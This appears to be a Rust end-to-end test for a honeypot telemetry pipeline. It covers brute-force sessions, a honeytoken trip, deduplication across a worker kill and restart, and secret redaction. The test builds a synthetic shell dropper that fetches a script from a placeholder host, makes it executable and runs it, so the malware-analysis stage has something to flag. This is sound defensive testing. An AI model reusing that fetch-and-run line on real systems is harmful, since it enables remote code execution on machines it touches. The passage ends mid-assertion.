//! End to end.
//!
//! * `every_dataset_end_to_end`: rsh-core's sample events through the in-memory harness.
//! * `bus_to_store_on_the_doubles`: a realistic stream through the bus client (JetStream in
//!   Docker when the local `nats` image is present, the in-process bus otherwise) into
//!   rsh-store's in-memory doubles, with a kill and a restart in the middle, read back through
//!   rsh-store's query API. Always runs.
//! * `bus_to_store_on_real_backends`: the same stream into real ClickHouse, PostgreSQL and
//!   RustFS (the dev stack's pinned images), only when every image is present locally (never
//!   pulled); containers are named `rsh-workers-test-*` and removed afterwards.
//!
//! The stream: a sample of every dataset, four constructed sessions from three sources on two
//! decoys, a brute force whose passwords must never be stored in clear, a honeytoken presented
//! as a password (one alert), a file whose synthetic sample sits in the object store (malware
//! analysis, indicators, an object row), an out-of-order event, duplicates (the same bytes
//! published again under a new bus id, and under the same bus id), a malformed message, and a
//! kill of the first process after its sinks wrote but before its checkpoint.
//!
//! The events carry fixed dates, and nothing here depends on the day the tests run. A bus
//! stamps each message with its own clock, so the in-process one gets [`ScenarioClock`]. A
//! JetStream server stamps the machine's clock: those runs widen ingest's clock sanity bounds
//! (`bus_to_store_with_a_bus_clock_a_year_ahead` proves that configuration without a server).

use crate::support;
use crate::support::docker;

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::sync::Arc;
use std::time::{Duration, Instant};

use bytes::Bytes;
use rsh_base::{CapturedCredential, CapturedSecret, Env, SystemEnv, TestEnv};
use rsh_bus::jetstream::{JetStreamBus, NatsAuth, NatsConfig, Secret as BusSecret};
use rsh_bus::memory::MemoryBus;
use rsh_bus::{ConsumerSpec, OutboundMessage, StorageKind, StreamSpec, Telemetry, Topology};
use rsh_core::event::{ArtifactOrigin, CredentialAttempt};
use rsh_core::ids::Id;
use rsh_core::{Dataset, Event, Timestamp};
use rsh_honeytoken::{
    Case, Discriminator, KeyEntry, KeyId, Keyring, KindClass, KindSpec, Minter, MinterConfig,
    NamedAlphabet, PlacementId,
};
use rsh_store::events::{EventStore, Filter, Order, SearchQuery, TimeRange};
use rsh_store::state::StateStoreExt;
use rsh_store::state::model::{
    Actor, ActorLink, Alert, Campaign, Feed, Honeytoken, Indicator, ObjectRecord, TokenState,
    TokenTrip,
};
use rsh_workers::app::{self, BusHandles, StoreHandles};
use rsh_workers::config::{StoreKind, WorkersConfig};
use rsh_workers::harness::{Harness, ScenarioClock, TEST_START_UNIX_SECS};
use rsh_workers::records::{AlertAction, DerivedRecord, PlacementInfo};
use rsh_workers::sinks::store::{DocKind, StoreBackends, StoreSinks};
use rsh_workers::source::BusSource;
use rsh_workers::stage::Services;
use rsh_workers::stages::credentials::CredentialSources;
use rsh_workers::stages::enrich::{MemoryPlacements, PlacementDirectory};
use rsh_workers::{Pipeline, Registry};
use sha2::{Digest, Sha256};

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn every_dataset_end_to_end() {
    let samples = support::samples();
    let mut h = Harness::builder().start().await.unwrap();
    for ev in &samples {
        h.send_event(ev, "farm-1").await.unwrap();
    }
    h.settle().await.unwrap();
    let stored = h.stored_events();
    let derived = h.derived();
    let published = h.published();
    let log = h.finish().await.unwrap();
    for (n, s) in log.all() {
        if !matches!(s, rsh_workers::source::Settlement::Ack) {
            eprintln!("message {n}: {s:?}");
        }
    }
    assert_eq!(stored.len(), samples.len(), "one stored event per sample");
    let v = support::schema();
    for (k, ev) in &stored {
        let errs = support::schema_errors(&v, ev);
        assert!(errs.is_empty(), "{k}: {errs:?}");
        assert!(
            ev.rshoney.extra.contains_key("pipeline"),
            "{k}: no pipeline block"
        );
        assert!(!ev.has_clear_secret(), "{k}: clear secret");
    }
    let sessions = derived
        .iter()
        .filter(|(_, d)| matches!(d, DerivedRecord::Session(_)))
        .count();
    assert!(sessions >= samples.len(), "sessions: {sessions}");
    let all = serde_json::to_vec(&(stored, derived, published)).unwrap();
    assert!(!support::contains(
        &all,
        support::SAMPLE_PASSWORD.as_bytes()
    ));
}

// ---------------------------------------------------------------------------------------------
// The stream
// ---------------------------------------------------------------------------------------------

const FARM: &str = "farm-1";
const BRUTE_PASSWORDS: [&str; 6] = [
    "Winter2026!e2e-a",
    "Winter2026!e2e-b",
    "Summer2026#e2e-c",
    "Autumn2026$e2e-d",
    "Spring2026%e2e-e",
    "Monsoon2026^e2e-f",
];
const SRC_BRUTE: &str = "203.0.113.31";
const SRC_FILE: &str = "192.0.2.41";
const SRC_WEB: &str = "198.51.100.77";
const SAMPLE_HOST: &str = "203.0.113.66";

/// One bus message.
#[derive(Clone)]
struct Msg {
    subject: String,
    payload: Vec<u8>,
    bus_id: String,
}

fn msg(ev: &Event, bus_id: &str) -> Msg {
    Msg {
        subject: format!(
            "rsh.farm.{}",
            ev.dataset().as_str().trim_start_matches("rshoney.")
        ),
        payload: serde_json::to_vec(ev).unwrap(),
        bus_id: bus_id.to_owned(),
    }
}

fn credential_event(
    user: &str,
    password: &str,
    sid: &str,
    decoy: &str,
    secs: i64,
    n: u64,
) -> Event {
    let mut ev = support::sample(Dataset::Credential);
    let cap = CapturedCredential {
        mechanism: "password".into(),
        username: Some(user.into()),
        domain: None,
        workstation: None,
        secret: CapturedSecret::Plaintext {
            password: password.into(),
        },
    };
    let a = CredentialAttempt::from_captured("ssh", &cap, None);
    ev.user = a.user;
    ev.rshoney.credential = Some(a.credential);
    support::readdress(ev, sid, SRC_BRUTE, decoy, secs, n)
}

/// A short shell text that fetches and runs a next stage (assembled from fragments, as in
/// `tests/stage_malware.rs`: no ready-made dropper line in the repository).
fn dropper_text(host: &str) -> Vec<u8> {
    let fetch = ["wg", "et"].concat();
    let perm = ["chm", "od"].concat();
    format!(
        "#!/bin/sh\ncd /tmp; {fetch} http://{host}/b.sh -O /tmp/.b; {perm} +x /tmp/.b; /tmp/.b\n"
    )
    .into_bytes()
}

#[allow(clippy::too_many_arguments)]
fn file_event(sid: &str, decoy: &str, secs: i64, n: u64, sha256: &str, size: u64) -> Event {
    let mut ev = support::readdress(
        support::sample(Dataset::File),
        sid,
        SRC_FILE,
        decoy,
        secs,
        n,
    );
    let f = ev.file.get_or_insert_with(Default::default);
    f.name = Some("b.sh".to_owned());
    f.size = Some(size);
    f.hash.get_or_insert_with(Default::default).sha256 = Some(sha256.to_owned());
    let a = ev.rshoney.artifact.get_or_insert_with(Default::default);
    a.origin = Some(ArtifactOrigin::Upload);
    a.names = Some(vec!["b.sh".to_owned()]);
    let o = a.object.get_or_insert_with(Default::default);
    o.sha256 = Some(sha256.to_owned());
    o.size = Some(size);
    ev
}

/// The stream, its expectations and the services the stages need.
struct Scenario {
    env: Arc<TestEnv>,
    /// Published before the first process starts.
    first: Vec<Msg>,
    /// Published to the first process, which is killed after its sinks wrote them.
    second: Vec<Msg>,
    /// Published to the second process.
    third: Vec<Msg>,
    /// Republished under the same bus id (dropped by the bus's duplicate window).
    same_bus_id: Vec<Msg>,
    /// Event ids of every valid input (each must be stored exactly once).
    ids: BTreeSet<String>,
    /// Ids per phase.
    ids_first: BTreeSet<String>,
    ids_second: BTreeSet<String>,
    /// Values that must appear nowhere.
    secrets: Vec<String>,
    /// Constructed sessions: id -> (source, expected events, earliest, latest).
    sessions: BTreeMap<String, (String, u64, Timestamp, Timestamp)>,
    brute_session: String,
    web_session: String,
    sample: Vec<u8>,
    sample_sha: String,
    token_id: Id<rsh_core::ids::kind::Honeytoken>,
    services: Services,
}

fn scenario(seed: u64) -> Scenario {
    let env = support::test_env(seed);
    let d1 = support::decoy_id(&env);
    let d2 = support::decoy_id(&env);
    let s_brute = support::session_id(&env);
    let s_file = support::session_id(&env);
    let s_web = support::session_id(&env);

    // Honeytoken: minted with a test keyring, planted (per the directory) as a known row.
    let spec = KindSpec::single(
        "test-api-key",
        KindClass::ApiKey,
        rsh_honeytoken::FormatSpec::charset("rshk_", NamedAlphabet::Base62, 30, Case::Sensitive),
    );
    let ring = Keyring::new(vec![KeyEntry::generate(KeyId(1), env.as_ref())]).unwrap();
    let minter = Minter::from_specs(ring, &[spec], MinterConfig::default()).unwrap();
    let placement = minter.new_placement(PlacementId(61), env.as_ref()).unwrap();
    let token = minter
        .mint(
            "test-api-key",
            &placement,
            &Discriminator::None,
            env.as_ref(),
        )
        .unwrap();
    let token_id: Id<rsh_core::ids::kind::Honeytoken> = Id::generate(env.as_ref());
    let mut placements = HashMap::new();
    placements.insert(
        61,
        PlacementInfo {
            honeytoken_id: Some(token_id.to_string()),
            decoy_id: Some(d1.clone()),
            planted_in: Some("/srv/app/.env".into()),
            ..PlacementInfo::default()
        },
    );
    let keys = rsh_credintel::InMemoryKeyProvider::new();
    keys.add_encryption_key(rsh_credintel::KeyId::new("enc-e2e"), [7u8; 32], true);
    keys.add_pepper(rsh_credintel::KeyId::new("pep-e2e"), [9u8; 32], true);
    let services = Services::new()
        .with(Arc::new(minter.scanner(env.clone() as Arc<dyn Env>)))
        .with(Arc::new(MemoryPlacements(placements)) as Arc<dyn PlacementDirectory>)
        .with(CredentialSources {
            keys: Some(Arc::new(keys)),
            ..CredentialSources::default()
        });

    let sample = dropper_text(SAMPLE_HOST);
    let sample_sha = hex::encode(Sha256::digest(&sample));

    let mut ids = BTreeSet::new();
    let mut sessions: BTreeMap<String, (String, u64, Timestamp, Timestamp)> = BTreeMap::new();
    let mut track = |ev: &Event, ids: &mut BTreeSet<String>| {
        let id = ev.event.id.clone().unwrap();
        assert!(ids.insert(id), "unique input ids");
        if let Some(sid) = ev.rshoney.session.as_ref().and_then(|s| s.id.clone())
            && [&s_brute, &s_file, &s_web].contains(&&sid)
        {
            let ip = ev.source.as_ref().and_then(|s| s.ip).unwrap().to_string();
            let e = sessions
                .entry(sid)
                .or_insert((ip, 0, ev.timestamp, ev.timestamp));
            e.1 += 1;
            e.2 = e.2.min(ev.timestamp);
            e.3 = e.3.max(ev.timestamp);
        }
    };

    // Phase 1: every dataset's sample, the start of the brute force, the web visit on the
    // file decoy, and a malformed message.
    let mut first = Vec::new();
    let mut ids_first = BTreeSet::new();
    for (i, mut ev) in support::samples().into_iter().enumerate() {
        if ev.event.id.as_deref().is_none_or(str::is_empty) {
            ev.event.id = Some(format!("{:032x}", 0xe2e5_0000u64 + i as u64));
        }
        track(&ev, &mut ids_first);
        first.push(msg(&ev, &format!("sample-{i}")));
    }
    let mut n = 0xe2e0_0000u64;
    let mut next = || {
        n += 1;
        n
    };
    for (i, pw) in BRUTE_PASSWORDS.iter().take(3).enumerate() {
        let k = next();
        let ev = credential_event("admin", pw, &s_brute, &d1, 100 + i as i64, k);
        track(&ev, &mut ids_first);
        first.push(msg(&ev, &format!("e2e-{k}")));
    }
    let k = next();
    let web = support::readdress(
        support::sample(Dataset::Http),
        &s_file,
        SRC_FILE,
        &d2,
        200,
        k,
    );
    track(&web, &mut ids_first);
    first.push(msg(&web, &format!("e2e-{k}")));
    first.push(Msg {
        subject: "rsh.farm.credential".into(),
        payload: format!(
            "{{\"user\":{{\"name\":\"admin\"}},\"password\":\"{}\"",
            BRUTE_PASSWORDS[0]
        )
        .into_bytes(),
        bus_id: "malformed-1".into(),
    });

    // Phase 2 (killed before its checkpoint): more attempts, the honeytoken, the file.
    let mut second = Vec::new();
    let mut ids_second = BTreeSet::new();
    for (i, pw) in BRUTE_PASSWORDS.iter().enumerate().skip(3).take(2) {
        let k = next();
        let ev = credential_event("admin", pw, &s_brute, &d1, 100 + i as i64, k);
        track(&ev, &mut ids_second);
        second.push(msg(&ev, &format!("e2e-{k}")));
    }
    let k = next();
    let trip = credential_event("svc-backup", &token.value, &s_brute, &d1, 106, k);
    track(&trip, &mut ids_second);
    second.push(msg(&trip, &format!("e2e-{k}")));
    let k = next();
    let file = file_event(&s_file, &d2, 210, k, &sample_sha, sample.len() as u64);
    track(&file, &mut ids_second);
    second.push(msg(&file, &format!("e2e-{k}")));

    // Phase 3 (after the restart): the last attempt, a web session whose first event
    // arrives last, and duplicates.
    let mut third = Vec::new();
    let mut ids_third = BTreeSet::new();
    let k = next();
    let ev = credential_event("admin", BRUTE_PASSWORDS[5], &s_brute, &d1, 107, k);
    track(&ev, &mut ids_third);
    third.push(msg(&ev, &format!("e2e-{k}")));
    let late_n = next();
    for secs in 301..=304 {
        let k = next();
        let ev = support::readdress(
            support::sample(Dataset::Http),
            &s_web,
            SRC_WEB,
            &d2,
            secs,
            k,
        );
        track(&ev, &mut ids_third);
        third.push(msg(&ev, &format!("e2e-{k}")));
    }
    let late = support::readdress(
        support::sample(Dataset::Http),
        &s_web,
        SRC_WEB,
        &d2,
        300,
        late_n,
    );
    track(&late, &mut ids_third);
    third.push(msg(&late, &format!("e2e-{late_n}")));
    // The same bytes again under new bus ids: the pipeline and the store must collapse them.
    for m in first.iter().skip(2).take(3).chain(second.iter().take(1)) {
        let mut d = m.clone();
        d.bus_id = format!("{}-again", m.bus_id);
        third.push(d);
    }
    // The same bus id again: the bus's duplicate window drops it.
    let same_bus_id = vec![first[1].clone(), second[0].clone()];

    for i in ids_first.iter().chain(&ids_second).chain(&ids_third) {
        ids.insert(i.clone());
    }
    let mut secrets: Vec<String> = BRUTE_PASSWORDS.iter().map(|s| (*s).to_owned()).collect();
    secrets.push(support::SAMPLE_PASSWORD.to_owned());
    secrets.push(token.value.clone());
    Scenario {
        env,
        first,
        second,
        third,
        same_bus_id,
        ids,
        ids_first,
        ids_second,
        secrets,
        sessions,
        brute_session: s_brute,
        web_session: s_web,
        sample,
        sample_sha,
        token_id,
        services,
    }
}

// ---------------------------------------------------------------------------------------------
// Bus, configuration, processes
// ---------------------------------------------------------------------------------------------

fn topology() -> Topology {
    let stream = |name: &str, subjects: &[&str]| StreamSpec {
        name: name.into(),
        subjects: subjects.iter().map(|s| (*s).to_owned()).collect(),
        max_age_secs: 0,
        max_bytes: 0,
        max_messages: 0,
        max_message_bytes: 0,
        replicas: 1,
        duplicate_window_secs: 120,
        storage: StorageKind::Memory,
    };
    Topology {
        streams: vec![
            stream("EVENTS", &["rsh.farm.>"]),
            stream("QUARANTINE", &["rsh.dlq.>"]),
        ],
        consumers: vec![
            ConsumerSpec {
                stream: "EVENTS".into(),
                name: "ingest".into(),
                filter_subjects: vec![],
                // Short, so that what the killed process held comes back quickly.
                ack_wait_ms: 3_000,
                max_deliveries: 20,
                dead_letter_subject: Some("rsh.dlq.ingest".into()),
                max_ack_pending: 1000,
            },
            ConsumerSpec {
                stream: "QUARANTINE".into(),
                name: "dlq-reader".into(),
                filter_subjects: vec![],
                ack_wait_ms: 30_000,
                max_deliveries: 5,
                dead_letter_subject: None,
                max_ack_pending: 1000,
            },
        ],
        kv_buckets: vec![],
    }
}

/// The scenario's events lie within its first minutes; the in-process bus stamps them an hour
/// after its start, as a farm's messages arrive after the events in them.
const BUS_DELAY_SECS: u64 = 3600;

/// What carries the stream.
#[derive(Clone, Copy)]
enum Carrier {
    /// JetStream in Docker when the image is present, else the in-process bus on the
    /// scenario's clock.
    Any,
    /// The in-process bus stamping this far past the scenario: what a real server's stamps
    /// look like when the test runs later.
    InProcessLater(u64),
}

/// The bus, the server behind it if any, whether its stamps are unrelated to the scenario's
/// dates, and the clock it stamps with.
async fn bus(
    carrier: Carrier,
) -> (
    BusHandles,
    Option<docker::NatsContainer>,
    bool,
    Arc<dyn Env>,
) {
    if matches!(carrier, Carrier::Any)
        && let Some(c) = docker::NatsContainer::start().await
    {
        let mut cfg = NatsConfig::new(c.url());
        cfg.auth = NatsAuth::UserPassword {
            user: "admin".into(),
            password: BusSecret::Inline("adminpw".into()),
        };
        let telemetry = Telemetry::default();
        let js = Arc::new(
            JetStreamBus::connect(&cfg, telemetry.clone())
                .await
                .unwrap(),
        );
        let handles = BusHandles {
            publisher: js.clone(),
            consumers: js.clone(),
            kv: js.clone(),
            provisioner: js,
            telemetry,
        };
        return (handles, Some(c), true, Arc::new(SystemEnv::new()));
    }
    let later = match carrier {
        Carrier::Any => {
            eprintln!("rsh-workers: no JetStream; the in-process bus carries the stream");
            0
        }
        Carrier::InProcessLater(secs) => secs,
    };
    let telemetry = Telemetry::default();
    let env: Arc<dyn Env> = Arc::new(ScenarioClock::new(
        TEST_START_UNIX_SECS + BUS_DELAY_SECS + later,
    ));
    (
        BusHandles::memory(
            Arc::new(MemoryBus::new(env.clone(), telemetry.clone())),
            telemetry,
        ),
        None,
        later > 0,
        env,
    )
}

/// For a bus on a clock unrelated to the scenario's dates: ingest must not take the difference
/// for a farm whose clock is wrong.
fn accept_any_bus_time(cfg: &mut WorkersConfig) {
    const CENTURY_SECS: u64 = 100 * 365 * 86_400;
    cfg.stages.insert(
        "ingest".into(),
        serde_json::json!({"clock_past_secs": CENTURY_SECS, "clock_future_secs": CENTURY_SECS}),
    );
}

fn alert_fixture(name: &str) -> String {
    format!(
        "{}/tests/fixtures/stage-alert/{name}",
        env!("CARGO_MANIFEST_DIR")
    )
}

/// The workers' configuration of both runs (the store section differs).
fn workers_config(kind: StoreKind) -> WorkersConfig {
    let yaml = format!(
        "sinks: {{ events: {{ kind: store }}, derived: {{ kind: store }} }}\n\
         state: {{ kind: store, name: e2e }}\n\
         stages:\n  alert: {{ rules_file: \"{}\", engine_file: \"{}\" }}\n  malware: {{}}\n",
        alert_fixture("illustrative-rules.yaml"),
        alert_fixture("illustrative-engine.yaml"),
    );
    let mut cfg = WorkersConfig::parse(&yaml).unwrap();
    cfg.store.kind = kind;
    cfg.pipeline.lanes = 2;
    cfg.pipeline.tick_interval_ms = 0;
    cfg.pipeline.checkpoint_interval_ms = 3_600_000;
    cfg.pipeline.heartbeat_ms = 1_000;
    cfg.pipeline.fetch_wait_ms = 100;
    let s = &mut cfg.store.sinks;
    s.ingest.linger_ms = 20;
    s.ingest.retry_base_ms = 20;
    s.ingest.retry_max_ms = 200;
    s.events_policy.max_delay_ms = 50;
    s.derived_policy.max_delay_ms = 50;
    cfg.ops.disabled = true;
    cfg
}

/// Where a run stores: a way to open the store per process, and a reader of the same data.
struct Target {
    label: &'static str,
    cfg: WorkersConfig,
    /// Memory: the shared doubles (each process builds its sinks over them). Real: `None`,
    /// each process connects afresh through `app::build_store`.
    shared: Option<StoreBackends>,
    /// The query side.
    read: StoreBackends,
    /// Clock of the store clients (S3 signing needs the real one).
    store_env: Arc<dyn Env>,
}

impl Target {
    fn open(&self) -> StoreHandles {
        match &self.shared {
            Some(b) => StoreHandles {
                backends: b.clone(),
                sinks: StoreSinks::build(b, self.store_env.clone(), &self.cfg.store.sinks).unwrap(),
            },
            None => app::build_store(&self.cfg, self.store_env.clone())
                .unwrap()
                .unwrap(),
        }
    }
}

/// One worker process: the binary's assembly (store, services, state, sinks) over a bus
/// consumer.
async fn start(target: &Target, bus: &BusHandles, sc: &Scenario) -> (Pipeline, StoreHandles) {
    let store = target.open();
    let services = app::store_services(sc.services.clone(), &target.cfg, &store);
    let state = app::build_state(&target.cfg.state, Some(bus), Some(&store.backends))
        .await
        .unwrap();
    let sinks = app::build_sinks(&target.cfg.sinks, Some(bus), Some(&store.sinks)).unwrap();
    let consumer = bus
        .consumers
        .bind_consumer("EVENTS", "ingest")
        .await
        .unwrap();
    let p = app::pipeline_builder(&target.cfg, sc.env.clone(), Registry::builtin(), services)
        .state(state)
        .sinks(sinks)
        .start(Box::new(BusSource::new(vec![consumer])))
        .await
        .unwrap();
    (p, store)
}

async fn publish(bus: &BusHandles, msgs: &[Msg]) {
    for m in msgs {
        bus.publisher
            .publish(
                OutboundMessage::new(m.subject.clone(), m.payload.clone())
                    .producer_id(FARM)
                    .schema_version("1")
                    .idempotency_key(m.bus_id.clone()),
            )
            .await
            .unwrap();
    }
}

// ---------------------------------------------------------------------------------------------
// Reading back
// ---------------------------------------------------------------------------------------------

/// Every stored event (a window of a month around the test clock), through the query API.
async fn stored(events: &dyn EventStore) -> Vec<Event> {
    let start = i64::try_from(TEST_START_UNIX_SECS).unwrap();
    let mut q = SearchQuery {
        range: TimeRange::new(
            Timestamp::from_unix_seconds(start - 30 * 86_400).unwrap(),
            Timestamp::from_unix_seconds(start + 30 * 86_400).unwrap(),
        ),
        filter: Filter::All,
        columns: None,
        order: Order::OldestFirst,
        limit: 1_000,
        after: None,
    };
    let mut out = Vec::new();
    loop {
        let page = events.search(&q).await.unwrap();
        for r in &page.rows {
            out.push(r.event().unwrap());
        }
        match page.next {
            Some(c) => q.after = Some(c),
            None => return out,
        }
    }
}

async fn wait_stored(events: &dyn EventStore, ids: &BTreeSet<String>, what: &str) {
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        let have: BTreeSet<String> = stored(events)
            .await
            .into_iter()
            .filter_map(|e| e.event.id)
            .collect();
        let missing = ids.difference(&have).count();
        if missing == 0 {
            return;
        }
        assert!(
            Instant::now() < deadline,
            "{what}: {missing} event(s) never stored"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// Everything the derived side wrote (documents, typed rows, checkpoint chunks), as text.
async fn everything(read: &StoreBackends, sinks: &StoreSinks) -> String {
    let mut all = Vec::new();
    for k in DocKind::ALL {
        for d in sinks.docs.list(*k, 100_000).await.unwrap() {
            all.push(serde_json::to_string(&d).unwrap());
        }
    }
    let st = read.state.as_ref();
    macro_rules! rows {
        ($t:ty) => {
            for v in st.list_all::<$t>(vec![], 10_000).await.unwrap() {
                all.push(format!("{:?}", v.record));
            }
        };
    }
    rows!(Alert);
    rows!(Actor);
    rows!(ActorLink);
    rows!(Campaign);
    rows!(Indicator);
    rows!(Feed);
    rows!(ObjectRecord);
    rows!(TokenTrip);
    rows!(Honeytoken);
    let ns = "rsh-workers/checkpoint/e2e";
    for key in read.docs.keys(ns, 10_000).await.unwrap() {
        if let Some(v) = read.docs.get(ns, &key).await.unwrap() {
            all.push(String::from_utf8_lossy(&v).into_owned());
        }
    }
    all.join("\n")
}

// ---------------------------------------------------------------------------------------------
// The run
// ---------------------------------------------------------------------------------------------

/// Runs the stream into `target` and checks everything; `dump` adds the backends' own dumps
/// to the secret scan (real run).
async fn run(
    mut target: Target,
    carrier: Carrier,
    seed: u64,
    dump: Option<&(dyn Fn() -> String + Sync)>,
) {
    let logs = support::logs();
    let sc = scenario(seed);
    let (bus, nats, foreign_clock, bus_clock) = bus(carrier).await;
    if foreign_clock {
        accept_any_bus_time(&mut target.cfg);
    }
    bus.provisioner.provision(&topology()).await.unwrap();
    eprintln!(
        "{}: bus {}",
        target.label,
        if nats.is_some() {
            "JetStream"
        } else {
            "in-process"
        }
    );
    // The farm's side: the sample in the object store, the planted token known to the state
    // store.
    let stored_obj = target
        .read
        .objects
        .put(Bytes::from(sc.sample.clone()))
        .await
        .unwrap();
    assert_eq!(stored_obj.sha256.to_hex(), sc.sample_sha);
    target
        .read
        .state
        .create(
            "usr:deception",
            &Honeytoken {
                id: sc.token_id,
                kind: "test-api-key".into(),
                label: "e2e bait".into(),
                decoy_id: None,
                placement: None,
                fingerprint: format!("e2e-{seed}"),
                state: TokenState::Planted,
            },
        )
        .await
        .unwrap();

    // First process.
    publish(&bus, &sc.first).await;
    let started = Instant::now();
    let (p1, _s1) = start(&target, &bus, &sc).await;
    wait_stored(target.read.events.as_ref(), &sc.ids_first, "phase 1").await;
    let c1 = p1.checkpoint().await.unwrap();
    assert!(c1 > 0);
    publish(&bus, &sc.second).await;
    publish(&bus, &sc.same_bus_id).await;
    wait_stored(target.read.events.as_ref(), &sc.ids_second, "phase 2").await;
    // Killed: the second phase is written but neither checkpointed nor acknowledged.
    p1.kill().await;

    // Second process: same store, same checkpoint name; the bus redelivers phase 2.
    let (p2, s2) = start(&target, &bus, &sc).await;
    publish(&bus, &sc.third).await;
    wait_stored(target.read.events.as_ref(), &sc.ids, "all").await;
    // Everything idle, then four hours pass by the bus's clock: the sessions close.
    let deadline = Instant::now() + Duration::from_secs(60);
    while p2.status().in_flight > 0 || p2.status().received == 0 {
        assert!(Instant::now() < deadline, "stalled: {:?}", p2.status());
        p2.checkpoint().await.unwrap();
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    // Sessions close by when their messages reached the bus, so the workers' clock must be
    // past the bus's.
    let behind = bus_clock
        .now()
        .duration_since(sc.env.now())
        .unwrap_or_default();
    sc.env.advance(behind + Duration::from_secs(4 * 3600));
    let deadline = Instant::now() + Duration::from_secs(60);
    loop {
        p2.tick().await.unwrap();
        p2.checkpoint().await.unwrap();
        let sessions = s2
            .sinks
            .reader
            .records(DocKind::Session, 10_000)
            .await
            .unwrap();
        let closed = sc.sessions.keys().all(|sid| {
            sessions.iter().any(|(_, r)| {
                matches!(r, DerivedRecord::Session(s) if &s.summary.session_id == sid && s.summary.closed)
            })
        });
        let analysed = target
            .read
            .state
            .list_all::<ObjectRecord>(vec![], 1_000)
            .await
            .unwrap()
            .iter()
            .any(|o| o.record.sha256 == sc.sample_sha && o.record.flagged);
        if closed && analysed && p2.status().in_flight == 0 {
            break;
        }
        assert!(
            Instant::now() < deadline,
            "closed={closed} analysed={analysed} {:?}",
            p2.status()
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    let metrics = format!(
        "{}\n{}\n{}",
        p2.metrics().render(),
        app::render_store_metrics(&s2.sinks),
        bus.render_metrics()
    );
    p2.drain(Duration::from_secs(30)).await.unwrap();
    let elapsed = started.elapsed();

    // ---- Every event exactly once, schema-valid, sealed.
    let events = stored(target.read.events.as_ref()).await;
    let mut seen: BTreeMap<String, usize> = BTreeMap::new();
    for ev in &events {
        *seen.entry(ev.event.id.clone().unwrap()).or_default() += 1;
    }
    let twice: Vec<_> = seen.iter().filter(|(_, n)| **n > 1).collect();
    assert!(twice.is_empty(), "stored more than once: {twice:?}");
    for id in &sc.ids {
        assert_eq!(seen.get(id), Some(&1), "{id}");
    }
    let v = support::schema();
    for ev in &events {
        let errs = support::schema_errors(&v, ev);
        assert!(errs.is_empty(), "{:?}: {errs:?}", ev.event.id);
        assert!(!ev.has_clear_secret(), "{:?}", ev.event.id);
    }
    let trips = events
        .iter()
        .filter(|e| {
            e.dataset() == Dataset::Honeytoken
                && !sc.ids.contains(e.event.id.as_deref().unwrap_or(""))
        })
        .count();
    assert_eq!(trips, 1, "one honeytoken event from the pipeline");

    // ---- Sessions closed with the right summaries (nothing counted twice after the kill).
    let docs = s2
        .sinks
        .reader
        .records(DocKind::Session, 10_000)
        .await
        .unwrap();
    let mut latest: BTreeMap<String, rsh_workers::records::SessionSummary> = BTreeMap::new();
    for (_, r) in docs {
        if let DerivedRecord::Session(s) = r {
            let e = latest
                .entry(s.summary.session_id.clone())
                .or_insert(s.summary.clone());
            if s.summary.version > e.version {
                *e = s.summary;
            }
        }
    }
    for (sid, (ip, n, first, last)) in &sc.sessions {
        let s = latest
            .get(sid)
            .unwrap_or_else(|| panic!("no session {sid}"));
        assert!(s.closed, "{sid}");
        assert_eq!(s.source.ip.as_deref(), Some(ip.as_str()), "{sid}");
        assert_eq!(s.first_seen, *first, "{sid}");
        assert_eq!(s.last_seen, *last, "{sid}");
        // Inputs only: duplicates and redeliveries are not counted again, and the pipeline's
        // own honeytoken event is not a session event.
        assert_eq!(s.counts.events, *n, "{sid}: {:?}", s.counts);
    }
    let brute = &latest[&sc.brute_session];
    assert_eq!(brute.counts.credentials, 7, "{:?}", brute.counts);
    assert_eq!(brute.counts.token_trips, 1, "{:?}", brute.counts);
    let web = &latest[&sc.web_session];
    assert!(
        web.counts.out_of_order + web.counts.late_events >= 1,
        "{:?}",
        web.counts
    );
    for (sid, s) in &latest {
        assert!(s.closed, "sample session {sid} not closed");
    }

    // ---- The honeytoken alert: raised once, one row; the token tripped once.
    let st = target.read.state.as_ref();
    let alerts = st.list_all::<Alert>(vec![], 10_000).await.unwrap();
    let trip_alerts: Vec<_> = alerts
        .iter()
        .filter(|a| a.record.rule == "high.honeytoken-trip")
        .collect();
    assert_eq!(trip_alerts.len(), 1, "{alerts:?}");
    let alert_docs = s2
        .sinks
        .reader
        .records(DocKind::Alert, 10_000)
        .await
        .unwrap();
    let opened = alert_docs
        .iter()
        .filter(|(_, r)| {
            matches!(r, DerivedRecord::Alert(a) if a.rule == "high.honeytoken-trip" && a.action == AlertAction::Opened)
        })
        .count();
    assert_eq!(opened, 1, "opened once");
    let token = st.get::<Honeytoken>(sc.token_id).await.unwrap().unwrap();
    assert_eq!(token.record.state, TokenState::Tripped);
    let token_trips = st.list_all::<TokenTrip>(vec![], 1_000).await.unwrap();
    assert_eq!(token_trips.len(), 1, "{token_trips:?}");

    // ---- The sample: analysed once, an object row, the host it mentions as an indicator.
    let objects = st.list_all::<ObjectRecord>(vec![], 1_000).await.unwrap();
    assert_eq!(
        objects
            .iter()
            .filter(|o| o.record.sha256 == sc.sample_sha)
            .count(),
        1
    );
    let analyses = s2
        .sinks
        .reader
        .records(DocKind::Finding, 10_000)
        .await
        .unwrap()
        .into_iter()
        .filter(|(_, r)| matches!(r, DerivedRecord::Finding(f) if f.kind == "malware_analysis"))
        .collect::<Vec<_>>();
    // Ours once (the rsh-core file sample's object is not in the store: reported missing).
    let ours: Vec<_> = analyses
        .iter()
        .filter(|(k, _)| k.contains(&sc.sample_sha))
        .collect();
    assert_eq!(ours.len(), 1, "analysed once: {ours:#?}");
    assert!(
        matches!(&ours[0].1, DerivedRecord::Finding(f) if f.summary.contains("malicious")),
        "{ours:?}"
    );
    let indicators = st.list_all::<Indicator>(vec![], 10_000).await.unwrap();
    assert!(
        indicators
            .iter()
            .any(|i| i.record.value.contains(SAMPLE_HOST)),
        "{indicators:?}"
    );

    // ---- The malformed message: dead-lettered, its detail without the secret.
    let dlq = bus
        .consumers
        .bind_consumer("QUARANTINE", "dlq-reader")
        .await
        .unwrap();
    let got = dlq.fetch(10, Duration::from_secs(2)).await.unwrap();
    assert_eq!(got.len(), 1, "one dead letter");
    let detail = got[0]
        .headers
        .get(rsh_bus::header::DLQ_DETAIL)
